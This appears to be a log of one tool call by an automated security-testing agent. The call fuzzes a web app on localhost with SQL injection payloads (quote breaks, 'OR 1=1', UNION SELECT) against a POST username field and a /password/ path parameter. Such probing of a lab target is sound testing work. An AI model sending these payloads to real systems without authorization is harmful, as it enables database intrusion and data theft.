# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_post_username","params":{"form":{"username":"{{params(pay)}}"},"fuzztag":true,"max-body-size":400,"max-requests":8,"method":"POST","url":"http://127.0.0.1:32912/","variables":{"pay":["test'","test' --","test' OR '1'='1","test' OR 1=1--","admin' OR '1'='1","test' UNION SELECT 1--","test\" OR \"1\"=\"1","test\\'"]}},"reason":"检测首页用户名是否拼接到 SQL 查询（错误/重定向差异）","tool_name":"do_http_request"},{"identifier":"sqli_path_username","params":{"fuzztag":true,"max-body-size":400,"max-requests":8,"url":"http://127.0.0.1:32912/password/{{params(pay)}}","variables":{"pay":["test%27","test%27%20--","test%27%20OR%20%271%27%3D%271","test%27%20OR%201%3D1--","admin%27%20OR%20%271%27%3D%271","test%22","test%27%20UNION%20SELECT%201--","10032%27"]}},"reason":"检测 /password/\u003cusername\u003e 路径参数是否拼接 SQL","tool_name":"do_http_request"}],"identifier":"sqli_probe_username"}
```

